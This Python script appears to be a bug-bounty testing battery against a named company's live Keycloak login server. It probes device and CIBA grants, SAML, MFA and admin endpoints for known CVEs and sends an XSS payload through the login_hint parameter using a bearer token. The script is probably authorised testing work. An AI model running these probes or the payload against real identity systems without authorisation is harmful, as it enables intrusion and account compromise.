#!/usr/bin/env python3
"""Session 5 — Keycloak 25.0.6 CVE applicability + MFA extension surface battery.
Own accounts only. GET probes + safe POSTs on our own session.
Evidence: runs/corporatetools/kc25-cve-battery.json
"""
import json, time, requests

K = "https://id.northwestregisteredagent.com"
R = "northwestregisteredagent.com"
REALM = f"{K}/auth/realms/{R}"
A = "https://accounts.northwestregisteredagent.com"
OUT = "runs/corporatetools/kc25-cve-battery.json"
H1 = "xxssrf"
res = {"captured": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "results": []}

def rec(name, r, extra=""):
    res["results"].append({"test": name, "status": r.status_code,
                           "body": r.text[:400], "extra": extra})
    print(f"[{r.status_code}] {name}: {r.text[:120]}".replace("\n", " "))

# ---------- 0. capability discovery from openid-config ----------
r = requests.get(f"{REALM}/.well-known/openid-configuration", timeout=20)
cfg = r.json()
interesting = {k: v for k, v in cfg.items() if any(
    s in k.lower() for s in ("backchannel", "device", "ciba", "grant_types",
                             "response_modes", "introspection", "revocation"))}
res["openid_config_subset"] = interesting
print(json.dumps(interesting, indent=1)[:1200])

TOK = open("/tmp/b-nw-api-tok.txt").read().strip()  # b@ exchanged token
BH = {"Authorization": f"Bearer {TOK}", "X-HackerOne-Handle": H1}

# ---------- 1. Device authorization grant enabled? (CVE-2026-105305 family) ----------
r = requests.post(f"{REALM}/protocol/openid-connect/auth/device",
                  data={"client_id": "ctfrontend"}, timeout=20)
rec("device_grant_ctfrontend", r)

# ---------- 2. CIBA enabled? (CVE-2026-97174 family) ----------
r = requests.post(f"{REALM}/protocol/openid-connect/backchannel-authentication",
                  data={"client_id": "ctfrontend", "scope": "openid",
                        "login_hint": "b@tolvix.xyz"}, timeout=20)
rec("ciba_backchannel_ctfrontend", r)

# ---------- 3. kcSanitize login-page stored XSS (CVE-2026-107889 family) ----------
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0 (X11; Linux x86_64) Chrome/158"
payload = '"><svg/onerror=alert(1)><a href="'
r = s.get(f"{REALM}/protocol/openid-connect/auth",
          params={"client_id": "ctfrontend",
                  "redirect_uri": "https://accounts.northwestregisteredagent.com/",
                  "response_mode": "fragment", "response_type": "code",
                  "scope": "openid", "login_hint": payload}, timeout=20)
rec("login_hint_xss_probe", r,
    extra="reflected_unescaped" if ('<svg/onerror' in r.text or '<svg' in r.text) else
          ("escaped_or_absent:" + ("svg" in r.text and "reflected_escaped" or "absent")))

# ---------- 4. SAML surface (CVE-2026-16442 / 117691 / 93998 family) ----------
for path in ("/protocol/saml", "/broker/saml/endpoint", "/broker/saml"):
    r = requests.get(f"{REALM}{path}", timeout=20, allow_redirects=False)
    rec(f"saml_probe[{path}]", r)

# ---------- 5. MFA extension surface dictionary (GET, own session) ----------
for path in ("/mfa/credentials", "/mfa/credentials/",
             "/mfa/status", "/mfa/send-code", "/mfa/config",
             "/mfa/credentials/6f0d021a-ef48-48f1-955b-c3553aa25a5a",
             "/mfa/credentials/6f0d021a-ef48-48f1-955b-c3553aa25a5a/verify"):
    r = requests.get(f"{REALM}{path}", headers=BH, timeout=20)
    rec(f"mfa_surface[{path}]", r)

# ---------- 6. Admin REST reachable? (CVE-2025-14083 family) ----------
for path in ("/admin/realms", "/admin/realms/" + R):
    r = requests.get(f"{K}/auth/{path}", headers=BH, timeout=20, allow_redirects=False)
    rec(f"admin_rest[{path}]", r)

json.dump(res, open(OUT, "w"), indent=1)
import os
os.chmod(OUT, 0o644)
print("saved", OUT)
